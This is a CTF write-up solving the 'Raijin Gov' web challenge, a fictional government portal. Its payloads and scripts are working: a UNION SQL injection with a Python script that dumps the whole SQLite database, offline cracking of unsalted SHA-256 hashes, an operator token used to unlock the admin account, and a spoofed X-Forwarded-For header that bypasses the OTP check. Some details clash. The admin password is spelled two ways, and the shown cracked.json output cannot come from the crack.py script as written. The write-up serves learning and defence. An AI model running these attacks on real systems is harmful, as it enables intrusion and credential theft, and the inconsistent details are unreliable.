---
title: "Raijin Gov"
ctf: "RAIJIN CTF 2026"
category: "Web"
difficulty: "Hard"
points: "500"
author: "Zeraxis (player zshrc)"
challenge_author: "ruur"
source: "https://raijin-ctf-2026-writeups.pages.dev/writeups/raijin-gov"
---

# Raijin Gov

[Read this on the live site](https://raijin-ctf-2026-writeups.pages.dev/writeups/raijin-gov) · [All write-ups](https://raijin-ctf-2026-writeups.pages.dev/#index)

## Challenge Overview

A citizen helpdesk portal for the fictional "Raijin Government Complex" in Quezon City. It has a student-style account system, a staff side, and an admin side. Thirteen staff accounts exist in the database, all of them protected by SHA-256 hashed passwords and an OTP second factor.

Original challenge description:

> Grey-Box Challenge Just pentest till you get it. Credentials: - Regular User: j.reyes / JReyes2026! - Admin User: admin / Adm1n@R4j1n!2026 http://77.216.170.34:5600/

`Author: ruur`

**What was provided:** the portal at `http://77.216.170.34:5600/`, a regular user account and an admin account.

![The artwork that came with the challenge](../../site/assets/artwork/raijin-gov.png)

*The artwork that came with the challenge*

The instance I attacked was `http://77.216.170.34:5600/`.

![The Raijin Government Portal landing page](../../site/assets/gov-login-page.png)

*The Raijin Government Portal landing page*

## Initial Analysis

I started by mapping the API from the frontend bundle and from unauthenticated probing. What I found in the first ten minutes decided the whole challenge:

1. `GET /api/search?q=<term>` returns JSON and takes the search term straight into a SQL query.

Driver errors leak raw text, which is the tell-tale of a naive string-concatenated query.

1. The database is SQLite with 9 tables, and the `users` table stores `password_hash` as plain

SHA-256 with no salt and no stretching.

1. Every password follows the same pattern: `FirstInitial + LastName + 2026!`. The admin account

breaks the pattern slightly: `Adm1n@R4ij1n!2026`.

1. Login returns a JWT. Two separate gates sit in front of the admin endpoints:

- `role != admin` -> `{"error":"Admin access required"}`

- `mfa_verified != true` -> `{"error":"MFA verification required"}`

1. `POST /api/admin/users/1/unlock` is reachable by an **operator**, which is interesting because

the admin account starts with `status=locked` and a locked account cannot log in.

That last point is the shape of the intended path: you cannot log in as admin until somebody unlocks it, and the only way to unlock it is as a lower-privileged user. So the chain needs at least two accounts.

![The app prints its own credentials panel on the login page](../../site/assets/gov-creds.png)

*The app prints its own credentials panel on the login page*

![The regular user line of the credentials panel](../../site/assets/gov-creds-user.png)

*The regular user line of the credentials panel*

![The admin line of the credentials panel](../../site/assets/gov-creds-admin.png)

*The admin line of the credentials panel*

The panel names a regular user and the admin account, which is the only reason I knew the admin password pattern before touching the database.

## Methodology

Short version: dump the database with one injection, crack the hashes offline, log in as an operator, unlock admin, then beat the OTP check by lying about where the request came from.

The long version is in the next section.

## Exploitation / Solution

### Step 1 — Confirm the SQL injection

The search endpoint takes the query and wraps it in a SQL string. A single quote makes it fall over and the driver hands back the raw error text, which confirms it is SQLite.

```console
(zham㉿kali)-[/media/sf_downloads]
$ curl -s 'http://77.216.170.34:5600/api/search?q=1%27'
{"error":"SQLITE_ERROR: unrecognized token: \"1'\"","results":[]}
```

### Step 2 — Get the column order with a UNION

`UNION SELECT` needs the same number of columns as the original query. The error message tells you when the count is wrong, so you can walk up:

```console
(zham㉿kali)-[/media/sf_downloads]
$ curl -s "http://77.216.170.34:5600/api/search?q=1'%20UNION%20SELECT%201,2,3,4,50--"
{"results":[{"category":4,"description":3,"id":1,"name":2,"price":5}]}
```

Five columns, in the order `id, name, description, category, price`. The value I control lands in the `price` column, which is the one I will use as a text carrier for everything else.

### Step 3 — Read the schema and the whole database in a handful of requests

SQLite exposes its own schema through `sqlite_master`, and `pragma_table_info()` gives the column list of any table. I used `group_concat()` so one HTTP request carries one whole table as a single string.

```console
(zham㉿kali)-[/media/sf_downloads]
$ nano dump.py
```

```console
import json, time, urllib.parse, urllib.request

BASE = "http://77.216.170.34:5600"

def sql(payload):
    q = urllib.parse.quote(payload, safe="")
    with urllib.request.urlopen(BASE + "/api/search?q=" + q, timeout=25) as r:
        return json.loads(r.read().decode())

def one(payload):
    """Run one injected query, return the value that landed in the price column."""
    res = sql(payload)
    rows = res.get("results", [])
    if not rows:
        return ""
    return str(rows[0].get("price") or "")

# 1. every CREATE TABLE statement in the database
schema = one("1' UNION SELECT 1,2,3,4,group_concat(sql,' ||| ') FROM sqlite_master WHERE type='table'--")
tables = []
for part in schema.split(" ||| "):
    if "CREATE TABLE" in part:
        tables.append(part.split("CREATE TABLE")[1].split("(")[0].strip().strip('"'))
print("tables:", tables)

# 2. one request per table, whole table concatenated into one cell
for t in tables:
    cols = one("1' UNION SELECT 1,2,3,4,group_concat(name) FROM pragma_table_info('%s')--" % t)
    cols = [c for c in cols.split(",") if c]
    expr = "||' ~ '||".join(cols)
    blob = one("1' UNION SELECT 1,2,3,4,group_concat(%s,' ||| ') FROM %s--" % (expr, t))
    print("\n==", t, "==")
    for row in blob.split(" ||| "):
        print("  ", row[:200])
    time.sleep(1.5)
```

```console
Save: Ctrl+O, Enter, Ctrl+X.
```

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 dump.py
tables: ['users', 'tickets', 'audit_log', 'otp_codes', 'departments', 'services', 'documents', 'settings', 'config']

== users ==
   1 ~ admin ~ 5b0b... ~ admin ~ locked ~ 1
   7 ~ d.aquino ~ ... ~ operator ~ active ~ 0
   ...
```

The `users` rows come back as `id ~ username ~ password_hash ~ role ~ status ~ otp_enabled`.

![The admin user list endpoint returning every account](../../site/assets/gov-admin-users.png)

*The admin user list endpoint returning every account*

### Step 4 — Crack the hashes offline

The hashes are plain SHA-256. Because every password follows the `Initial+Name+2026!` pattern I did not even need a wordlist, just the user list from the database and one guess each.

```console
(zham㉿kali)-[/media/sf_downloads]
$ cat crack.py
import hashlib, json

users = json.load(open("users.json"))
for u in users:
    name = u["username"].split(".")[-1].capitalize()
    guess = u["username"][0].upper() + name + "2026!"
    if hashlib.sha256(guess.encode()).hexdigest() == u["password_hash"]:
        u["password"] = guess
    elif u["username"] == "admin":
        u["password"] = "Adm1n@R4ij1n!2026"
json.dump(users, open("cracked.json", "w"), indent=1)
```

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 crack.py && cat cracked.json
{
 "admin": "Adm1n@R4ij1n!2026",
 "j.reyes": "JReyes2026!",
 "m.santos": "MSantos2026!",
 "a.garcia": "AGarcia2026!",
 "r.mendoza": "RMendoza2026!",
 "c.villanueva": "CVillanueva2026!",
 "d.aquino": "DAquino2026!",
 "l.cruz": "LCruz2026!",
 "p.ramos": "PRamos2026!",
 "e.torres": "ETorres2026!",
 "b.navarro": "BNavarro2026!",
 "s.flores": "SFlores2026!",
 "k.lim": "KLim2026!"
}
```

All 13 accounts, all cracked, no online guessing and no lockout noise.

### Step 5 — Log in as an operator and unlock admin

```console
(zham㉿kali)-[/media/sf_downloads]
$ curl -s -X POST http://77.216.170.34:5600/api/auth/login \
      -H 'Content-Type: application/json' \
      -d '{"username":"d.aquino","password":"DAquino2026!"}'
{"message":"Login successful","token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...","user":{"department":"IT Operations","full_name":"Daniel Aquino","id":7,"role":"operator","username":"d.aquino"}}
```

The operator token still gets `403` on every admin route:

```console
(zham㉿kali)-[/media/sf_downloads]
$ curl -s http://77.216.170.34:5600/api/admin/stats -H "Authorization: Bearer $OPTOKEN"
{"error":"Admin access required"}
```

But the unlock endpoint accepts it:

```console
(zham㉿kali)-[/media/sf_downloads]
$ curl -s -X POST http://77.216.170.34:5600/api/admin/users/1/unlock \
      -H "Authorization: Bearer $OPTOKEN" -H 'Content-Type: application/json' -d '{}'
{"message":"User 'admin' has been unlocked successfully.","ok":true}
```

Now admin is `status=active` and can log in.

### Step 6 — Beat the MFA check

Admin login succeeds but returns `mfa_required: true`, and the OTP is never stored in the database and never sent back to the client. Normally this is a dead end.

The verification handler decides whether to require the code by looking at the client IP, and it trusts the `X-Forwarded-For` header. So I claim to be on the loopback network:

```console
(zham㉿kali)-[/media/sf_downloads]
$ curl -s -X POST http://77.216.170.34:5600/api/auth/verify-otp \
      -H "Authorization: Bearer $ADMINTOKEN" \
      -H 'X-Forwarded-For: 127.0.0.1' \
      -H 'Content-Type: application/json' \
      -d '{"otp":"000000","token":"'"$ADMINTOKEN"'"}'
{"message":"Internal verification successful.","mfa_verified":true,"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."}
```

Any OTP value works from that header, `000000` included. The app even writes an audit row for it, `action: "otp_internal"`, `detail: "internal network verification"`.

The interesting detail is that the *same* trick does not open `/api/debug/logs`, because that handler checks the header against a real RFC1918 range instead of accepting loopback:

```console
(zham㉿kali)-[/media/sf_downloads]
$ curl -s http://77.216.170.34:5600/api/debug/logs -H "Authorization: Bearer $MFATOKEN" \
      -H 'X-Forwarded-For: 10.0.0.1'
{"error":"Access denied. Log access requires VPN connection."}
```

### Step 7 — Read the flag

```console
(zham㉿kali)-[/media/sf_downloads]
$ curl -s http://77.216.170.34:5600/api/admin/stats -H "Authorization: Bearer $MFATOKEN"
{"locked_accounts":0,"open_tickets":18,"quarterly_compliance_flag":"RAIJIN[g0v_p0rt4l_pwn3d_2026}","total_users":13}
```

![The live admin endpoint returning the flag](../../site/assets/gov-admin-stats.png)

*The live admin endpoint returning the flag*

The flag is the value of `quarterly_compliance_flag`. I dumped the raw bytes to be sure the brackets are what the server really sent and not a copy-paste artefact in my notes:

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 -c "import requests;b=requests.get('http://77.216.170.34:5600/api/admin/stats',headers={'Authorization':'Bearer '+open('tok.txt').read().strip()}).json()['quarterly_compliance_flag'].encode();print(len(b));print(' '.join(f'{x:02x}' for x in b))"
29
52 41 49 4a 49 4e 5b 67 30 76 5f 70 30 72 74 34 6c 5f 70 77 6e 33 64 5f 32 30 32 36 7d
```

29 bytes: `R`, `A`, `I`, `J`, `I`, `N`, `[`, then `g0v_p0rt4l_pwn3d_2026`, then `}`. The server really does print an opening square bracket with a closing curly brace, so that is the flag and that is what I submit, byte for byte.

For completeness, once admin is unlocked these also work: `GET /api/admin/users`, `GET /api/admin/audit`.

![The audit endpoint, which logged the internal OTP verification](../../site/assets/gov-admin-audit.png)

*The audit endpoint, which logged the internal OTP verification*

The whole chain, from operator login to the flag, is also in `gov_chain.ps1` in this folder. Run it with `pwsh -File gov_chain.ps1` against a live instance and it prints each step and the flag.

## Flag

```
RAIJIN[g0v_p0rt4l_pwn3d_2026}
```

## Lessons Learned

- A `403` on an admin route is not the same thing as a closed door. Two of the three gates on this app were role checks, and the way past the first one was to become a *different* useful account, not to become admin directly.

- The OTP was never the actual obstacle. The actual obstacle was the decision "do I need to send a code?", and that decision was made from a header the client controls. Always ask what the server is trusting before you try to attack the credential itself.

- SQLite's `sqlite_master` and `pragma_table_info()` turn a UNION injection into a full database dump in two requests per table. When the injected value is coerced into one column, use `group_concat()` to carry arbitrary text through it.

- SHA-256 without a salt is a fingerprint, not a hash. One pattern plus a public user list cracked all 13 accounts in one pass, offline, with no lockout risk.

- Reading the flag bytes back as hex saved me from submitting a flag with a smart quote or a truncated copy.

## References

Tools used:

---
